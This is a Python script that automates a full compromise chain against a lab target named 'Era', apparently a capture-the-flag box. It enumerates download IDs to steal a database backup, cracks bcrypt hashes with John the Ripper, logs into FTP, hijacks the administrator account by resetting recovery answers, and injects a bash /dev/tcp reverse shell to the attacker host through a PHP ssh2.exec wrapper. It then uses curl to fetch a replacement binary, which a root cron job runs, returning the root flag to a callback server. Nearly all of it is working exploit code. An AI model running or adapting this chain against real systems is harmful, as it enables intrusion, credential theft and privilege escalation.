#!/usr/bin/env python3
"""Player-side Era chain: public HTTP -> backup IDOR -> bcrypt recovery -> FTP
-> admin recovery -> PHP SSH2 command execution -> eric -> signed-monitor root.
Runs outside the target container on an isolated Docker network.
"""
from __future__ import annotations

import ftplib
import http.cookiejar
import io
import os
import re
import socket
import sqlite3
import subprocess
import threading
import time
import urllib.parse
import urllib.request
import zipfile

BASE = "http://target"
HOST = "file.era.test"
ATTACKER = "attacker"
CALLBACK_PORT = 8088
SHELL_PORT = 4444
WORDLIST = "/opt/era-wordlist.txt"
TIMEOUT = 150

class CallbackServer:
    def __init__(self):
        self.root_flag = None
        self.monitor = open("/opt/era-monitor-signed", "rb").read()
        self.http = socket.socket()
        self.http.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.http.bind(("0.0.0.0", CALLBACK_PORT))
        self.http.listen(8)
        self.http.settimeout(1)
        self.thread = threading.Thread(target=self.serve, daemon=True)
        self.thread.start()

    def serve(self):
        while True:
            try:
                conn, _ = self.http.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            with conn:
                conn.settimeout(3)
                data = b""
                while b"\r\n\r\n" not in data and len(data) < 65536:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                header, _, body = data.partition(b"\r\n\r\n")
                line = header.split(b"\r\n", 1)[0]
                if line.startswith(b"GET /monitor "):
                    payload = self.monitor
                    response = (b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
                                + f"Content-Length: {len(payload)}\r\nConnection: close\r\n\r\n".encode()
                                + payload)
                    conn.sendall(response)
                elif line.startswith(b"POST /rootflag "):
                    match = re.search(rb"Content-Length: (\d+)", header, re.I)
                    needed = int(match.group(1)) if match else 0
                    while len(body) < needed:
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                        body += chunk
                    self.root_flag = urllib.parse.parse_qs(body.decode(errors="replace"))
                    conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK")
                else:
                    conn.sendall(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")

class PlayerShell:
    def __init__(self):
        self.listener = socket.socket()
        self.listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.listener.bind(("0.0.0.0", SHELL_PORT))
        self.listener.listen(1)
        self.listener.settimeout(TIMEOUT)
        self.conn = None
        self.buffer = b""

    def accept(self):
        self.conn, _ = self.listener.accept()
        self.conn.settimeout(8)

    def command(self, command: str, marker: str):
        assert self.conn is not None
        self.conn.sendall((command + "; echo " + marker + "\n").encode())
        data = b""
        deadline = time.time() + 12
        while marker.encode() not in data and time.time() < deadline:
            try:
                chunk = self.conn.recv(8192)
            except socket.timeout:
                continue
            if not chunk:
                raise RuntimeError("reverse shell disconnected")
            data += chunk
        if marker.encode() not in data:
            raise RuntimeError("shell command timed out: " + command)
        return data.decode(errors="replace")

def request(opener, path, data=None, raw_query=None):
    url = BASE + path
    if raw_query is not None:
        url += "?" + raw_query
    req = urllib.request.Request(url, data=data, headers={"Host": HOST, "User-Agent": "Era-Player-E2E/1.0"})
    return opener.open(req, timeout=20)

def make_opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

def login(opener, username, password):
    body = urllib.parse.urlencode({"username": username, "password": password}).encode()
    response = request(opener, "/login.php", body)
    return response.geturl()

def crack_hashes(db_path):
    db = sqlite3.connect(db_path)
    rows = db.execute("SELECT user_name,user_password FROM users").fetchall()
    db.close()
    hashes = "/tmp/era-hashes.txt"
    with open(hashes, "w") as out:
        for name, value in rows:
            out.write(f"{name}:{value}\n")
    subprocess.run(["john", "--format=bcrypt", f"--wordlist={WORDLIST}", hashes],
                   check=True, timeout=90, stdout=subprocess.DEVNULL)
    shown = subprocess.check_output(["john", "--show", "--format=bcrypt", hashes], text=True)
    cracked = {}
    for line in shown.splitlines():
        match = re.match(r"([^:]+):([^:]+):", line)
        if match:
            cracked[match.group(1)] = match.group(2)
    if cracked.get("eric") != "america" or cracked.get("yuri") != "mustang":
        raise RuntimeError("bcrypt cracking did not recover the expected user credentials")
    print("PASS: bcrypt hashes from the downloaded SQLite backup cracked with John")
    return cracked

def main():
    # Public landing page is the only starting locator. Discover the portal
    # hostname from its business link rather than hard-coding it as an input.
    landing = urllib.request.urlopen(BASE + "/", timeout=15).read().decode()
    if "Client file portal" not in landing or "file.era.test" not in landing:
        raise RuntimeError("public landing page did not expose the client portal")
    print("PASS: public IP:80 landing page reveals the file portal hostname")

    # The portal Host is now grounded in the observed landing-page link.
    guest = make_opener()
    page = request(guest, "/register.php").read().decode()
    if "Create an account" not in page:
        raise RuntimeError("portal registration page unavailable")
    request(guest, "/register.php", urllib.parse.urlencode({
        "username": "era_player", "password": "PlayerPass123"
    }).encode()).read()
    login(guest, "era_player", "PlayerPass123")
    print("PASS: register and authenticate a normal portal account")

    # Enumerate numeric download IDs via the authenticated application.
    backup = None
    found_id = None
    for file_id in range(1, 201):
        try:
            payload = request(guest, "/download.php", raw_query=f"id={file_id}&dl=true").read()
        except Exception:
            continue
        if payload.startswith(b"PK\x03\x04") and b"filedb.sqlite" in zipfile.ZipFile(io.BytesIO(payload)).namelist():
            backup, found_id = payload, file_id
            break
    if backup is None:
        raise RuntimeError("numeric download enumeration did not find the site backup")
    with zipfile.ZipFile(io.BytesIO(backup)) as archive:
        archive.extract("filedb.sqlite", "/tmp/era-backup")
    db_path = "/tmp/era-backup/filedb.sqlite"
    print(f"PASS: IDOR enumeration discovered backup file ID {found_id} and extracted SQLite")
    credentials = crack_hashes(db_path)

    # FTP is a separate real service. Verify the discovered deployment audit
    # and the PHP SSH2 module export before using the portal's preview feature.
    ftp = ftplib.FTP()
    ftp.connect("target", 21, timeout=15)
    ftp.login("yuri", credentials["yuri"])
    audit = io.BytesIO()
    ftp.retrbinary("RETR deployment/transfer-audit.txt", audit.write)
    if b"ERA migration audit" not in audit.getvalue() or b"Reference: TTP{" not in audit.getvalue():
        raise RuntimeError("FTP deployment audit did not contain its expected reference")
    module = io.BytesIO()
    ftp.retrbinary("RETR php8.2_conf/ssh2.so", module.write)
    if not module.getvalue().startswith(b"\x7fELF"):
        raise RuntimeError("FTP PHP SSH2 module was not an ELF shared object")
    ftp.quit()
    print("PASS: cracked yuri credentials authenticate to FTP and expose deployment/SSH2 artifacts")

    # Use the compromised ordinary account to overwrite the admin recovery
    # answers, then establish a fresh administrator recovery session.
    yuri = make_opener()
    login(yuri, "yuri", credentials["yuri"])
    answers = {"username": "admin_ef01cab31aa", "new_answer1": "player-school",
               "new_answer2": "player-pet", "new_answer3": "player-city"}
    request(yuri, "/reset.php", urllib.parse.urlencode(answers).encode()).read()
    admin = make_opener()
    admin_body = {"username": "admin_ef01cab31aa", "answer1": "player-school",
                  "answer2": "player-pet", "answer3": "player-city"}
    request(admin, "/security_login.php", urllib.parse.urlencode(admin_body).encode()).read()
    admin_page = request(admin, "/manage.php").read().decode()
    if "Administration audit" not in admin_page:
        raise RuntimeError("recovery login did not establish the administrator session")
    print("PASS: yuri session resets admin recovery answers and obtains administrator session")

    # Receive a real reverse shell through the HTTP file-preview -> PHP
    # ssh2.exec stream wrapper. The trailing application path is intentionally
    # absorbed by the shell's command argument, as in the public exploit.
    shell = PlayerShell()
    accept_thread = threading.Thread(target=shell.accept, daemon=True)
    accept_thread.start()
    command = ("bash -c 'bash -i >& /dev/tcp/" + ATTACKER + "/" + str(SHELL_PORT) +
               " 0>&1;true'")
    fmt = "ssh2.exec://eric:america@127.0.0.1/" + urllib.parse.quote(command, safe="/:@")
    query = "id=54&show=true&format=" + fmt
    request(admin, "/download.php", raw_query=query)
    accept_thread.join(TIMEOUT)
    if shell.conn is None:
        raise RuntimeError("HTTP preview did not establish the SSH2 reverse shell")
    identity = shell.command("id -un", "ERA_USER_ID")
    if "eric" not in identity:
        raise RuntimeError("SSH2 shell did not execute as eric")
    user_output = shell.command("cat /home/eric/user.txt", "ERA_USER_FLAG")
    user_flag = re.search(r"TTP\{[a-z2-7]{16}\}", user_output)
    if not user_flag:
        raise RuntimeError("could not retrieve User Flag through the player shell")
    print("PASS: HTTP SSH2 preview obtained a real eric shell and exact User Flag")

    # The attacker prepares a separately signed ELF with the same accepted
    # signer identity. It reports its EUID and reads the protected Flag only
    # when the genuine root cron executes it on the target.
    shell.command("curl -fsS http://" + ATTACKER + ":" + str(CALLBACK_PORT) +
                  "/monitor -o /tmp/era-monitor-player && "
                  "cat /tmp/era-monitor-player > /opt/AV/periodic-checks/monitor",
                  "ERA_MONITOR_REPLACED")
    print("PASS: eric replaced the group-writable monitor through the acquired shell")
    deadline = time.time() + TIMEOUT
    while time.time() < deadline and not getattr(callback, "root_flag", None):
        time.sleep(1)
    result = callback.root_flag
    if not result or result.get("uid") != ["0"]:
        raise RuntimeError("modified signed monitor did not report execution as root")
    root_flag = result.get("flag", [""])[0].strip()
    if not re.fullmatch(r"TTP\{[a-z2-7]{16}\}", root_flag):
        raise RuntimeError("root cron callback did not return a valid Root Flag")
    print("PASS: genuine root cron executed modified signed ELF and returned Root Flag")
    print("PASS: Era complete fresh-instance player chain (Archive -> Identity -> FTP -> User -> Root)")

    shell.conn.close()
    shell.listener.close()
    callback.http.close()

# Construct the signed proof ELF before starting the target-facing exploit.
callback = None
if __name__ == "__main__":
    callback = CallbackServer()
    main()
